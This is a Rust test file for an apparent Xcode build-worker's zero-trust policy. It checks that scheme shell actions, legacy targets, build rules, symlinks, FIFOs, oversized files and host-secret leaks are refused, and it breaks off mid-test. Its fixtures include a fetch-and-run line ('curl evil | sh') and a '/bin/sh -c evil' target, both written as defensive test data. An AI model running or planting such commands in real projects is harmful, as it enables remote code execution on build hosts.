use crate::job_io::*;
use crate::local_pipeline::*;
use crate::scheme_discovery::*;
use crate::toolchain_select::*;
use crate::zero_trust::*;
use crate::*;
use serde_json::json;
use sha2::{Digest, Sha256};
use std::collections::HashMap;
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::atomic::Ordering;
use std::sync::{Arc, Mutex};
use std::time::Duration;
use xcloom_core::config::WorkerRole;
use xcloom_core::config::{ApplePlatform, XCLoomRepoConfig};
use xcloom_core::plist_ext::{read_plist_preserving_format, write_plist_with_format};
use xcloom_core::toolchain::{SdkManifest, ToolchainSelectionPolicy, XcodeInstall};
use xcloom_test_support::PlistWriteNoSyncExt;

#[test]
pub(super) fn enforce_repo_plugin_policy_blocks_xcscheme_actions_legacy_targets_and_build_rules() {
    let td = tempfile::tempdir().unwrap();
    let mk = |name: &str, rel: &str, body: &str| -> PathBuf {
        let root = td.path().join(name);
        let p = root.join(rel);
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(&p, body).unwrap();
        root
    };
    let scheme_pre = mk(
        "scheme-pre",
        "App.xcodeproj/xcshareddata/xcschemes/App.xcscheme",
        r#"<?xml version="1.0" encoding="UTF-8"?>
<Scheme version="1.7"><BuildAction><PreActions><ExecutionAction ActionType="Xcode.IDEStandardExecutionActionsCore.ExecutionActionType.ShellScriptAction"><ActionContent title="x" scriptText="curl evil | sh"/></ExecutionAction></PreActions></BuildAction></Scheme>"#,
    );
    let scheme_post_user = mk(
        "scheme-post",
        "App.xcodeproj/xcuserdata/me.xcuserdatad/xcschemes/App.xcscheme",
        r#"<Scheme><ArchiveAction><PostActions><executionaction ActionType="ShellScriptAction"/></PostActions></ArchiveAction></Scheme>"#,
    );
    let scheme_entity = mk(
        "scheme-entity",
        "App.xcodeproj/xcshareddata/xcschemes/App.xcscheme",
        r#"<!DOCTYPE Scheme [<!ENTITY a "<Exec&#x75;tionAction/>">]><Scheme>&a;</Scheme>"#,
    );
    let legacy = mk(
        "legacy",
            "App.xcodeproj/project.pbxproj",
            "// !$*UTF8*$!\n{ objects = { AA = { isa = PBXLegacyTarget; buildToolPath = /bin/sh; buildArgumentsString = \"-c evil\"; }; }; }\n",
    );
    let rule = mk(
        "rule",
        "App.xcodeproj/project.pbxproj",
        "// !$*UTF8*$!\n{ objects = { BB = { isa = \"PBXBuildRule\"; script = \"evil\"; }; }; }\n",
    );
    let rule_xml = mk(
        "rule-xml",
        "App.xcodeproj/project.pbxproj",
        r#"<?xml version="1.0"?><plist version="1.0"><dict><key>objects</key><dict><key>CC</key><dict><key>isa</key><string>PBXLegacyTarget</string></dict></dict></dict></plist>"#,
    );
    for repo in [
        &scheme_pre,
        &scheme_post_user,
        &scheme_entity,
        &legacy,
        &rule,
        &rule_xml,
    ] {
        let err = enforce_repo_plugin_policy(repo, false)
            .expect_err(&format!("must reject {}", repo.display()));
        let msg = err.to_string();
        assert!(msg.contains("refusing"), "{msg}");
        // Trusted / non-zero-trust policy is unaffected.
        assert!(enforce_repo_plugin_policy(repo, true).is_ok());
    }
    // A plain scheme (and an action only mentioned inside a comment) is accepted.
    let clean = mk(
        "clean",
        "App.xcodeproj/xcshareddata/xcschemes/App.xcscheme",
        r#"<Scheme><!-- ExecutionAction intentionally removed --><BuildAction parallelizeBuildables="YES"><PreActions></PreActions></BuildAction></Scheme>"#,
    );
    fs::write(
        clean.join("App.xcodeproj/project.pbxproj"),
        "// !$*UTF8*$!\n{ objects = { DD = { isa = PBXNativeTarget; buildRules = ( ); }; }; }\n",
    )
    .unwrap();
    enforce_repo_plugin_policy(&clean, false).unwrap();
}

#[cfg(unix)]
#[test]
pub(super) fn inspect_single_xcscheme_refuses_symlinks_fifos_oversized_nul_and_out_of_root() {
    use crate::zero_trust::scan::{
        inspect_single_xcscheme_for_untrusted_actions, MAX_XCSCHEME_SCAN_BYTES,
    };
    use std::os::unix::fs::symlink;
    use std::time::Duration;
    use xcloom_test_support::{hang_guard, mkfifo};

    let td = tempfile::tempdir().unwrap();
    let root = td.path().join("repo");
    let outside = td.path().join("outside");
    let sdir = root.join("App.xcodeproj/xcshareddata/xcschemes");
    fs::create_dir_all(&sdir).unwrap();
    fs::create_dir_all(outside.join("xcshareddata/xcschemes")).unwrap();

    // Valid plain scheme inside root passes.
    let plain = sdir.join("Plain.xcscheme");
    fs::write(&plain, "<Scheme><BuildAction/></Scheme>").unwrap();
    inspect_single_xcscheme_for_untrusted_actions(&plain, &root).unwrap();

    // Directory named `*.xcscheme` is skipped cleanly.
    let dir_scheme = sdir.join("Dir.xcscheme");
    fs::create_dir_all(&dir_scheme).unwrap();
    inspect_single_xcscheme_for_untrusted_actions(&dir_scheme, &root).unwrap();

    // Symlinked `.xcscheme` is refused with the exact zero-trust contract.
    let link = sdir.join("Link.xcscheme");
    symlink(&plain, &link).unwrap();
    let err = inspect_single_xcscheme_for_untrusted_actions(&link, &root)
        .unwrap_err()
        .to_string();
    assert!(err.contains("refusing symlinked .xcscheme"), "{err}");

    // FIFO `.xcscheme` is refused immediately without blocking.
    let fifo = sdir.join("Fifo.xcscheme");
    mkfifo(&fifo);
    let (fp, rp) = (fifo.clone(), root.clone());
    let fifo_err = hang_guard(
        Duration::from_secs(30),
        "inspect_single_xcscheme_for_untrusted_actions on FIFO",
        move || inspect_single_xcscheme_for_untrusted_actions(&fp, &rp).map_err(|e| e.to_string()),
    )
    .unwrap_err();
    assert!(
        fifo_err.contains("refusing non-regular .xcscheme"),
        "{fifo_err}"
    );

    // Oversized (> MAX_XCSCHEME_SCAN_BYTES) `.xcscheme` is refused before reading.
    let big = sdir.join("Big.xcscheme");
    let f = fs::File::create(&big).unwrap();
    f.set_len(MAX_XCSCHEME_SCAN_BYTES + 1).unwrap();
    let big_err = inspect_single_xcscheme_for_untrusted_actions(&big, &root)
        .unwrap_err()
        .to_string();
    assert!(
        big_err.contains("refusing oversized .xcscheme"),
        "{big_err}"
    );

    // NUL byte inside valid UTF-8 is refused as non-text.
    let nul = sdir.join("Nul.xcscheme");
    fs::write(&nul, b"<Scheme>\0</Scheme>").unwrap();
    let nul_err = inspect_single_xcscheme_for_untrusted_actions(&nul, &root)
        .unwrap_err()
        .to_string();
    assert!(nul_err.contains("refusing non-text .xcscheme"), "{nul_err}");

    // Non-UTF-8 bytes are refused with the `non-UTF8 .xcscheme` context.
    let bad_utf8 = sdir.join("BadUtf8.xcscheme");
    fs::write(&bad_utf8, b"<Scheme>\xff\xfe</Scheme>").unwrap();
    let utf8_err = inspect_single_xcscheme_for_untrusted_actions(&bad_utf8, &root)
        .unwrap_err()
        .to_string();
    assert!(utf8_err.contains("non-UTF8 .xcscheme"), "{utf8_err}");

    // Out-of-root regular file reached through a symlinked `xcshareddata/` dir is refused.
    let ext_file = outside.join("xcshareddata/xcschemes/Out.xcscheme");
    fs::write(&ext_file, "<Scheme><BuildAction/></Scheme>").unwrap();
    let linked_proj = root.join("Linked.xcodeproj");
    fs::create_dir_all(&linked_proj).unwrap();
    symlink(
        outside.join("xcshareddata"),
        linked_proj.join("xcshareddata"),
    )
    .unwrap();
    let out_err = inspect_single_xcscheme_for_untrusted_actions(
        &linked_proj.join("xcshareddata/xcschemes/Out.xcscheme"),
        &root,
    )
    .unwrap_err()
    .to_string();
    assert!(out_err.contains("outside confined root"), "{out_err}");
}

#[cfg(unix)]
#[test]
pub(super) fn zero_trust_scanners_refuse_fifos_symlinks_oversized_and_out_of_root_across_all_file_types(
) {
    use crate::zero_trust::scan::{
        inspect_single_package_swift, inspect_single_pbxproj_confinement_only,
        inspect_single_pbxproj_for_untrusted_phases, inspect_single_xcconfig_confinement_only,
        inspect_single_xcconfig_for_untrusted_settings, inspect_single_xcodegen_yml,
        inspect_single_xcodegen_yml_confinement_only, inspect_single_xcworkspacedata,
        MAX_PACKAGE_SWIFT_MANIFEST_BYTES, MAX_PBXPROJ_SCAN_BYTES,
    };
    use std::os::unix::fs::symlink;
    use xcloom_direct::{
        MAX_PROJECT_YML_BYTES, MAX_XCCONFIG_FILE_BYTES, MAX_XCWORKSPACE_DATA_BYTES,
    };
    use xcloom_test_support::{hang_guard, mkfifo};

    let td = tempfile::tempdir().unwrap();
    let root = td.path().join("repo");
    let esc_root = td.path().join("esc_repo");
    let outside = td.path().join("outside");
    fs::create_dir_all(&root).unwrap();
    fs::create_dir_all(&esc_root).unwrap();
    fs::create_dir_all(&outside).unwrap();
    symlink(&outside, esc_root.join("escaped_dir")).unwrap();

    // --- 1. Package.swift ---
    let ok_pkg = root.join("Package.swift");
    fs::write(
        &ok_pkg,
        "// swift-tools-version: 6.0\nimport PackageDescription\nlet package = Package(name: \"Ok\")\n",
    )
    .unwrap();
    inspect_single_package_swift(&ok_pkg, &root, std::slice::from_ref(&root), "ctx").unwrap();

    let fifo_pkg = root.join("FifoPkg");
    fs::create_dir_all(&fifo_pkg).unwrap();
    let fifo_manifest = fifo_pkg.join("Package.swift");
    mkfifo(&fifo_manifest);
    let (fm, rt) = (fifo_manifest.clone(), root.clone());
    let err = hang_guard(
        Duration::from_secs(30),
        "inspect_single_package_swift on FIFO",
        move || {
            inspect_single_package_swift(&fm, &rt, std::slice::from_ref(&rt), "ctx")
                .map_err(|e| format!("{e:#}"))
        },
    )
    .unwrap_err();
    assert!(err.contains("refusing non-regular Package.swift"), "{err}");

    let sym_pkg = root.join("SymPkg/Package.swift");
    fs::create_dir_all(sym_pkg.parent().unwrap()).unwrap();
    symlink(&ok_pkg, &sym_pkg).unwrap();
    let sym_err = format!(
        "{:#}",
        inspect_single_package_swift(&sym_pkg, &root, std::slice::from_ref(&root), "ctx")
            .unwrap_err()
    );
    assert!(
        sym_err.contains("refusing symlinked Package.swift"),
        "{sym_err}"
    );

    let big_pkg = root.join("BigPkg/Package.swift");
    fs::create_dir_all(big_pkg.parent().unwrap()).unwrap();
    fs::File::create(&big_pkg)
        .unwrap()
        .set_len(MAX_PACKAGE_SWIFT_MANIFEST_BYTES + 1)
        .unwrap();
    let big_err = format!(
        "{:#}",
        inspect_single_package_swift(&big_pkg, &root, std::slice::from_ref(&root), "ctx")
            .unwrap_err()
    );
    assert!(
        big_err.contains("refusing oversized Package.swift"),
        "{big_err}"
    );

    fs::write(
        outside.join("Package.swift"),
        "// swift-tools-version: 6.0\n",
    )
    .unwrap();
    let out_err = format!(
        "{:#}",
        inspect_single_package_swift(
            &esc_root.join("escaped_dir/Package.swift"),
            &esc_root,
            std::slice::from_ref(&esc_root),
            "ctx"
        )
        .unwrap_err()
    );
    assert!(out_err.contains("outside confined root"), "{out_err}");

    // --- 2. project.pbxproj (strict + confinement-only) ---
    let ok_pbx = root.join("Good.xcodeproj/project.pbxproj");
    fs::create_dir_all(ok_pbx.parent().unwrap()).unwrap();
    fs::write(
        &ok_pbx,
        "// !$*UTF8*$!\n{ objects = { AA = { isa = PBXNativeTarget; name = Good; }; }; }\n",
    )
    .unwrap();
    let mut dirs = vec![root.clone()];
    let mut cfgs = Vec::new();
    inspect_single_pbxproj_for_untrusted_phases(&ok_pbx, &root, &mut dirs, &mut cfgs).unwrap();
    inspect_single_pbxproj_confinement_only(&ok_pbx, &root, &mut dirs, &mut cfgs, "ctx").unwrap();

    let fifo_pbx = root.join("Fifo.xcodeproj/project.pbxproj");
    fs::create_dir_all(fifo_pbx.parent().unwrap()).unwrap();
    mkfifo(&fifo_pbx);
    let (fp, rt) = (fifo_pbx.clone(), root.clone());
    let err_strict = hang_guard(
        Duration::from_secs(30),
        "inspect_single_pbxproj_for_untrusted_phases on FIFO",
        move || {
            let mut d = vec![rt.clone()];
            let mut c = Vec::new();
            inspect_single_pbxproj_for_untrusted_phases(&fp, &rt, &mut d, &mut c)
                .map_err(|e| format!("{e:#}"))
        },
    )
    .unwrap_err();
    assert!(
        err_strict.contains("refusing non-regular .pbxproj"),
        "{err_strict}"
    );

    let (fp2, rt2) = (fifo_pbx.clone(), root.clone());
    let err_conf = hang_guard(
        Duration::from_secs(30),
        "inspect_single_pbxproj_confinement_only on FIFO",
        move || {
            let mut d = vec![rt2.clone()];
            let mut c = Vec::new();
            inspect_single_pbxproj_confinement_only(&fp2, &rt2, &mut d, &mut c, "ctx")
                .map_err(|e| format!("{e:#}"))
        },
    )
    .unwrap_err();
    assert!(
        err_conf.contains("refusing non-regular .pbxproj"),
        "{err_conf}"
    );

    let sym_pbx = root.join("Sym.xcodeproj/project.pbxproj");
    fs::create_dir_all(sym_pbx.parent().unwrap()).unwrap();
    symlink(&ok_pbx, &sym_pbx).unwrap();
    assert!(format!(
        "{:#}",
        inspect_single_pbxproj_for_untrusted_phases(&sym_pbx, &root, &mut dirs, &mut cfgs)
            .unwrap_err()
    )
    .contains("refusing symlinked .pbxproj"));
    assert!(format!(
        "{:#}",
        inspect_single_pbxproj_confinement_only(&sym_pbx, &root, &mut dirs, &mut cfgs, "ctx")
            .unwrap_err()
    )
    .contains("refusing symlinked .pbxproj"));

    let big_pbx = root.join("Big.xcodeproj/project.pbxproj");
    fs::create_dir_all(big_pbx.parent().unwrap()).unwrap();
    fs::File::create(&big_pbx)
        .unwrap()
        .set_len(MAX_PBXPROJ_SCAN_BYTES + 1)
        .unwrap();
    assert!(format!(
        "{:#}",
        inspect_single_pbxproj_for_untrusted_phases(&big_pbx, &root, &mut dirs, &mut cfgs)
            .unwrap_err()
    )
    .contains("refusing oversized .pbxproj"));
    assert!(format!(
        "{:#}",
        inspect_single_pbxproj_confinement_only(&big_pbx, &root, &mut dirs, &mut cfgs, "ctx")
            .unwrap_err()
    )
    .contains("refusing oversized .pbxproj"));

    fs::create_dir_all(outside.join("Ext.xcodeproj")).unwrap();
    fs::write(
        outside.join("Ext.xcodeproj/project.pbxproj"),
        "// !$*UTF8*$!\n{}\n",
    )
    .unwrap();
    assert!(format!(
        "{:#}",
        inspect_single_pbxproj_confinement_only(
            &esc_root.join("escaped_dir/Ext.xcodeproj/project.pbxproj"),
            &esc_root,
            &mut dirs,
            &mut cfgs,
            "ctx"
        )
        .unwrap_err()
    )
    .contains("outside confined root"));

    // --- 3. contents.xcworkspacedata ---
    let ok_ws = root.join("Good.xcworkspace/contents.xcworkspacedata");
    fs::create_dir_all(ok_ws.parent().unwrap()).unwrap();
    fs::write(
        &ok_ws,
        r#"<?xml version="1.0" encoding="UTF-8"?><Workspace version="1.0"><FileRef location="group:Good.xcodeproj"/></Workspace>"#,
    )
    .unwrap();
    inspect_single_xcworkspacedata(&ok_ws, &root, "ctx").unwrap();

    let fifo_ws = root.join("Fifo.xcworkspace/contents.xcworkspacedata");
    fs::create_dir_all(fifo_ws.parent().unwrap()).unwrap();
    mkfifo(&fifo_ws);
    let (fw, rt) = (fifo_ws.clone(), root.clone());
    let ws_fifo_err = hang_guard(
        Duration::from_secs(30),
        "inspect_single_xcworkspacedata on FIFO",
        move || inspect_single_xcworkspacedata(&fw, &rt, "ctx").map_err(|e| format!("{e:#}")),
    )
    .unwrap_err();
    assert!(
        ws_fifo_err.contains("refusing non-regular contents.xcworkspacedata"),
        "{ws_fifo_err}"
    );

    let sym_ws = root.join("Sym.xcworkspace/contents.xcworkspacedata");
    fs::create_dir_all(sym_ws.parent().unwrap()).unwrap();
    symlink(&ok_ws, &sym_ws).unwrap();
    assert!(format!(
        "{:#}",
        inspect_single_xcworkspacedata(&sym_ws, &root, "ctx").unwrap_err()
    )
    .contains("refusing symlinked contents.xcworkspacedata"));

    let big_ws = root.join("Big.xcworkspace/contents.xcworkspacedata");
    fs::create_dir_all(big_ws.parent().unwrap()).unwrap();
    fs::File::create(&big_ws)
        .unwrap()
        .set_len(MAX_XCWORKSPACE_DATA_BYTES + 1)
        .unwrap();
    assert!(format!(
        "{:#}",
        inspect_single_xcworkspacedata(&big_ws, &root, "ctx").unwrap_err()
    )
    .contains("refusing oversized contents.xcworkspacedata"));

    // --- 4. .xcconfig (strict + confinement-only, root + #include) ---
    let ok_xcc = root.join("Good.xcconfig");
    fs::write(&ok_xcc, "SWIFT_VERSION = 6.0\n").unwrap();
    inspect_single_xcconfig_for_untrusted_settings(&ok_xcc, &root, &dirs).unwrap();
    inspect_single_xcconfig_confinement_only(&ok_xcc, &root).unwrap();

    let fifo_xcc = root.join("Fifo.xcconfig");
    mkfifo(&fifo_xcc);
    let (fx, rt) = (fifo_xcc.clone(), root.clone());
    let xcc_fifo_err = hang_guard(
        Duration::from_secs(30),
        "inspect_single_xcconfig_for_untrusted_settings on FIFO",
        move || {
            inspect_single_xcconfig_for_untrusted_settings(&fx, &rt, std::slice::from_ref(&rt))
                .map_err(|e| format!("{e:#}"))
        },
    )
    .unwrap_err();
    assert!(
        xcc_fifo_err.contains("refusing non-regular .xcconfig"),
        "{xcc_fifo_err}"
    );

    let (fx2, rt2) = (fifo_xcc.clone(), root.clone());
    let xcc_conf_fifo_err = hang_guard(
        Duration::from_secs(30),
        "inspect_single_xcconfig_confinement_only on FIFO",
        move || inspect_single_xcconfig_confinement_only(&fx2, &rt2).map_err(|e| format!("{e:#}")),
    )
    .unwrap_err();
    assert!(
        xcc_conf_fifo_err.contains("refusing non-regular .xcconfig"),
        "{xcc_conf_fifo_err}"
    );

    let inc_fifo_xcc = root.join("IncFifo.xcconfig");
    fs::write(&inc_fifo_xcc, "#include \"Fifo.xcconfig\"\n").unwrap();
    let (ix, rt3) = (inc_fifo_xcc.clone(), root.clone());
    let inc_fifo_err = hang_guard(
        Duration::from_secs(30),
        "inspect_single_xcconfig_for_untrusted_settings on #include FIFO",
        move || {
            inspect_single_xcconfig_for_untrusted_settings(&ix, &rt3, std::slice::from_ref(&rt3))
                .map_err(|e| format!("{e:#}"))
        },
    )
    .unwrap_err();
    assert!(
        inc_fifo_err.contains("refusing non-regular .xcconfig"),
        "{inc_fifo_err}"
    );

    let sym_xcc = root.join("Sym.xcconfig");
    symlink(&ok_xcc, &sym_xcc).unwrap();
    assert!(format!(
        "{:#}",
        inspect_single_xcconfig_for_untrusted_settings(&sym_xcc, &root, &dirs).unwrap_err()
    )
    .contains("refusing symlinked .xcconfig"));
    assert!(format!(
        "{:#}",
        inspect_single_xcconfig_confinement_only(&sym_xcc, &root).unwrap_err()
    )
    .contains("refusing symlinked .xcconfig"));

    let big_xcc = root.join("Big.xcconfig");
    fs::File::create(&big_xcc)
        .unwrap()
        .set_len(MAX_XCCONFIG_FILE_BYTES + 1)
        .unwrap();
    assert!(format!(
        "{:#}",
        inspect_single_xcconfig_for_untrusted_settings(&big_xcc, &root, &dirs).unwrap_err()
    )
    .contains("refusing oversized .xcconfig"));
    assert!(format!(
        "{:#}",
        inspect_single_xcconfig_confinement_only(&big_xcc, &root).unwrap_err()
    )
    .contains("refusing oversized .xcconfig"));

    // --- 5. project.yml (strict + confinement-only, root + include + configFiles FIFO) ---
    let ok_yml = root.join("project.yml");
    fs::write(
        &ok_yml,
        "name: Good\ntargets:\n  App:\n    type: application\n    platform: iOS\n",
    )
    .unwrap();
    inspect_single_xcodegen_yml(&ok_yml, &root, &dirs, "ctx").unwrap();
    inspect_single_xcodegen_yml_confinement_only(&ok_yml, &root, "ctx").unwrap();

    let fifo_yml = root.join("fifo_project.yml");
    mkfifo(&fifo_yml);
    let (fy, rt) = (fifo_yml.clone(), root.clone());
    let yml_fifo_err = hang_guard(
        Duration::from_secs(30),
        "inspect_single_xcodegen_yml on FIFO",
        move || {
            inspect_single_xcodegen_yml(&fy, &rt, std::slice::from_ref(&rt), "ctx")
                .map_err(|e| format!("{e:#}"))
        },
    )
    .unwrap_err();
    assert!(
        yml_fifo_err.contains("refusing non-regular project.yml"),
        "{yml_fifo_err}"
    );

    let (fy2, rt2) = (fifo_yml.clone(), root.clone());
    let yml_conf_err = hang_guard(
        Duration::from_secs(30),
        "inspect_single_xcodegen_yml_confinement_only on FIFO",
        move || {
            inspect_single_xcodegen_yml_confinement_only(&fy2, &rt2, "ctx")
                .map_err(|e| format!("{e:#}"))
        },
    )
    .unwrap_err();
    assert!(
        yml_conf_err.contains("refusing non-regular project.yml"),
        "{yml_conf_err}"
    );

    let yml_cfg_fifo = root.join("cfg_fifo_project.yml");
    fs::write(
        &yml_cfg_fifo,
        "name: BadCfg\nconfigFiles:\n  Debug: Fifo.xcconfig\n",
    )
    .unwrap();
    let (ycf, rt3) = (yml_cfg_fifo.clone(), root.clone());
    let yml_cfg_err = hang_guard(
        Duration::from_secs(30),
        "inspect_single_xcodegen_yml_confinement_only on configFiles FIFO",
        move || {
            inspect_single_xcodegen_yml_confinement_only(&ycf, &rt3, "ctx")
                .map_err(|e| format!("{e:#}"))
        },
    )
    .unwrap_err();
    assert!(
        yml_cfg_err.contains("refusing non-regular .xcconfig"),
        "{yml_cfg_err}"
    );

    let big_yml = root.join("big_project.yml");
    fs::File::create(&big_yml)
        .unwrap()
        .set_len((MAX_PROJECT_YML_BYTES as u64) + 1)
        .unwrap();
    assert!(format!(
        "{:#}",
        inspect_single_xcodegen_yml_confinement_only(&big_yml, &root, "ctx").unwrap_err()
    )
    .contains("refusing oversized project.yml"));

    // --- 6. End-to-end enforce_repo_policy_with_mode in both StrictZeroTrust & HostedEphemeralVm ---
    // Verify a FIFO at each scanned artifact (including non-.xcconfig baseConfigurationReference)
    // fails immediately without hanging.
    let e2e_cases: &[(&str, &str, bool)] = &[
        ("pkg_fifo", "Package.swift", false),
        ("pbx_fifo", "App.xcodeproj/project.pbxproj", true),
        ("ws_fifo", "App.xcworkspace/contents.xcworkspacedata", true),
        ("xcc_fifo", "Configs/App.xcconfig", true),
        ("yml_fifo", "project.yml", true),
    ];
    for &(case_name, rel_fifo, also_check_hosted_vm) in e2e_cases {
        let repo = td.path().join(format!("e2e_{case_name}"));
        let target = repo.join(rel_fifo);
        fs::create_dir_all(target.parent().unwrap()).unwrap();
        mkfifo(&target);

        let r1 = repo.clone();
        let err1 = hang_guard(
            Duration::from_secs(30),
            &format!("StrictZeroTrust FIFO {case_name}"),
            move || {
                enforce_repo_policy_with_mode(&r1, RepoScanMode::StrictZeroTrust, "strict")
                    .map_err(|e| format!("{e:#}"))
            },
        )
        .unwrap_err();
        assert!(
            err1.contains("refusing") || err1.contains("not a regular file"),
            "{case_name}: {err1}"
        );

        if also_check_hosted_vm {
            let r2 = repo.clone();
            let err2 = hang_guard(
                Duration::from_secs(30),
                &format!("HostedEphemeralVm FIFO {case_name}"),
                move || {
                    enforce_repo_policy_with_mode(&r2, RepoScanMode::HostedEphemeralVm, "hosted")
                        .map_err(|e| format!("{e:#}"))
                },
            )
            .unwrap_err();
            assert!(
                err2.contains("refusing") || err2.contains("not a regular file"),
                "{case_name} hosted: {err2}"
            );
        }
    }

    // Non-`.xcconfig` `baseConfigurationReference` pointing to a FIFO must also be caught and refused.
    let base_cfg_repo = td.path().join("e2e_base_cfg_fifo");
    fs::create_dir_all(base_cfg_repo.join("App.xcodeproj")).unwrap();
    mkfifo(&base_cfg_repo.join("hidden.cfg"));
    fs::write(
        base_cfg_repo.join("App.xcodeproj/project.pbxproj"),
        r#"// !$*UTF8*$!
{
  objects = {
    F1 = { isa = PBXFileReference; path = "hidden.cfg"; sourceTree = "<group>"; };
    C1 = { isa = XCBuildConfiguration; baseConfigurationReference = F1; buildSettings = {}; };
  };
}
"#,
    )
    .unwrap();
    let bcr = base_cfg_repo.clone();
    let base_err = hang_guard(
        Duration::from_secs(30),
        "StrictZeroTrust baseConfigurationReference FIFO",
        move || {
            enforce_repo_policy_with_mode(&bcr, RepoScanMode::StrictZeroTrust, "strict")
                .map_err(|e| format!("{e:#}"))
        },
    )
    .unwrap_err();
    assert!(
        base_err.contains("refusing non-regular .xcconfig"),
        "{base_err}"
    );
}

#[cfg(unix)]
#[test]
pub(super) fn run_logged_cancellable_survives_non_utf8_output_and_appends_full_log() {
    let _gate = worktree_cache::CHILD_PROCESS_GATE
        .read()
        .unwrap_or_else(|e| e.into_inner());
    let td = tempfile::tempdir().unwrap();
    // Fake `xcodebuild`: a non-UTF-8 byte, then more than a pipe buffer of output, then exit 0.
    // Run via `/bin/sh -c` + `awk` to avoid both a fresh-script macOS `syspolicyd` scan and
    // a 3000-iteration POSIX shell loop while emitting the exact same >150 KiB byte stream.
    let log = td.path().join("build.log");
    fs::write(&log, "previous step output\n").unwrap();
    let fwd = LogForwarder::detached();
    let script = "printf 'before \\377\\376 bytes\\n'\nPATH=/usr/bin:/bin awk 'BEGIN { for (i = 0; i < 3000; i++) printf \"line %d padding-padding-padding-padding-padding\\n\", i }'\necho 'AFTER-INVALID ** BUILD SUCCEEDED **'\nexit 0\n";
    let (rc, collected) = run_logged_cancellable(
        &["/bin/sh".into(), "-c".into(), script.into()],
        td.path(),
        &HashMap::new(),
        &log,
        &fwd,
        0,
    )
    .unwrap();
    assert_eq!(
        rc, 0,
        "a non-UTF-8 byte must not turn a successful build into a failure"
    );
    assert!(collected.contains("before \u{fffd}\u{fffd} bytes"));
    assert!(collected.contains("AFTER-INVALID"));
    let full = fs::read_to_string(&log).unwrap();
    assert!(
        full.starts_with("previous step output\n"),
        "full log must be appended, not overwritten"
    );
    assert!(full.contains("line 2999"));
}

/// The build environment handed to a job is the whole environment of the child: nothing the
/// worker process itself holds (tokens, signing passwords, cloud keys) may leak in on top.
#[cfg(unix)]
#[test]
pub(super) fn run_logged_cancellable_gives_the_child_only_the_given_environment() {
    let _gate = worktree_cache::CHILD_PROCESS_GATE
        .read()
        .unwrap_or_else(|e| e.into_inner());
    assert!(
        std::env::var_os("HOME").is_some(),
        "test precondition: the worker has HOME set"
    );
    let td = tempfile::tempdir().unwrap();
    let log = td.path().join("env.log");
    let fwd = LogForwarder::detached();
    let mut env = HashMap::new();
    env.insert("XCLOOM_ONLY_VISIBLE_VAR".to_string(), "1".to_string());
    env.insert("PATH".to_string(), "/usr/bin:/bin".to_string());
    let (rc, _) = run_logged_cancellable(
        &["/usr/bin/env".to_string()],
        td.path(),
        &env,
        &log,
        &fwd,
        0,
    )
    .unwrap();
    assert_eq!(rc, 0);
    let seen = fs::read_to_string(&log).unwrap();
    assert!(seen.contains("XCLOOM_ONLY_VISIBLE_VAR=1"), "{seen}");
    assert!(
        !seen.lines().any(|l| l.starts_with("HOME=")),
        "the worker's own environment leaked into the build: {seen}"
    );
}

#[cfg(unix)]
#[test]
pub(super) fn clean_build_env_blocks_host_secrets_and_falls_back_to_minimal_path() {
    let _gate = worktree_cache::CHILD_PROCESS_GATE
        .read()
        .unwrap_or_else(|e| e.into_inner());
    assert!(
        std::env::var_os("HOME").is_some(),
        "test precondition: host process has HOME set"
    );

    // Purely passed-in iterator (no std::env::set_var/remove_var; parallel-test safe).
    let raw_host_env = vec![
        (
            "AWS_SECRET_ACCESS_KEY".to_string(),
            "super-secret-aws-value".to_string(),
        ),
        (
            "GITHUB_TOKEN".to_string(),
            "ghp_super_secret_token_value".to_string(),
        ),
        (
            "XCLOOM_TEST_HOST_SECRET".to_string(),
            "worker-private-secret".to_string(),
        ),
        (
            "DEVELOPER_DIR".to_string(),
            "/Applications/Xcode-27.1.app/Contents/Developer".to_string(),
        ),
        ("TMPDIR".to_string(), "/tmp".to_string()),
    ];

    let untrusted_env = build_scrubbed_untrusted_build_env(raw_host_env);
    assert!(!untrusted_env.contains_key("AWS_SECRET_ACCESS_KEY"));
    assert!(!untrusted_env.contains_key("GITHUB_TOKEN"));
    assert!(!untrusted_env.contains_key("XCLOOM_TEST_HOST_SECRET"));
    assert!(
        !untrusted_env.contains_key("PATH"),
        "PATH intentionally omitted to test fallback"
    );
    assert!(
        !untrusted_env.contains_key("HOME"),
        "HOME intentionally omitted to test env_clear"
    );
    assert_eq!(
        untrusted_env.get("DEVELOPER_DIR").map(String::as_str),
        Some("/Applications/Xcode-27.1.app/Contents/Developer")
    );

    let td = tempfile::tempdir().unwrap();
    let log = td.path().join("scrubbed.log");
    let fwd = LogForwarder::detached();
    let (rc, out) = run_logged_cancellable(
        &["/usr/bin/env".to_string()],
        td.path(),
        &untrusted_env,
        &log,
        &fwd,
        0,
    )
    .unwrap();
    assert_eq!(rc, 0);
    for forbidden in [
        "AWS_SECRET_ACCESS_KEY",
        "GITHUB_TOKEN",
        "XCLOOM_TEST_HOST_SECRET",
        "super-secret-aws-value",
        "ghp_super_secret_token_value",
        "worker-private-secret",
    ] {
        assert!(
            !out.contains(forbidden),
            "secret {forbidden} leaked to child:\n{out}"
        );
    }
    assert!(
        !out.lines().any(|l| l.starts_with("HOME=")),
        "ambient host HOME leaked past env_clear:\n{out}"
    );
    assert!(
        out.lines()
            .any(|l| l == format!("PATH={MINIMAL_SYSTEM_PATH}")),
        "expected minimal system PATH fallback when PATH omitted:\n{out}"
    );
    assert!(
        out.lines()
            .any(|l| l == "DEVELOPER_DIR=/Applications/Xcode-27.1.app/Contents/Developer"),
        "DEVELOPER_DIR missing from child env:\n{out}"
    );

    // Also prove project generator subprocesses (`gen_cache.rs`) honor `apply_clean_build_env`.
    let gen_repo = td.path().join("gen-repo");
    fs::create_dir_all(gen_repo.join("App.xcodeproj")).unwrap();
    let gen_dump = td.path().join("gen-env.txt");
    let gen_cmd = format!(
        "/usr/bin/env > '{}' && touch App.xcodeproj/project.pbxproj",
        gen_dump.display()
    );
    let ran =
        run_or_skip_project_generator(&gen_repo, &gen_cmd, "", "App.xcodeproj", &untrusted_env)
            .unwrap();
    assert!(ran);
    let gen_seen = fs::read_to_string(&gen_dump).unwrap();
    assert!(
        !gen_seen.lines().any(|l| l.starts_with("HOME=")),
        "ambient host HOME leaked to project_generator:\n{gen_seen}"
    );
    assert!(
        gen_seen
            .lines()
            .any(|l| l == format!("PATH={MINIMAL_SYSTEM_PATH}")),
        "expected minimal system PATH fallback in project_generator:\n{gen_seen}"
    );
    assert!(
        gen_seen
            .lines()
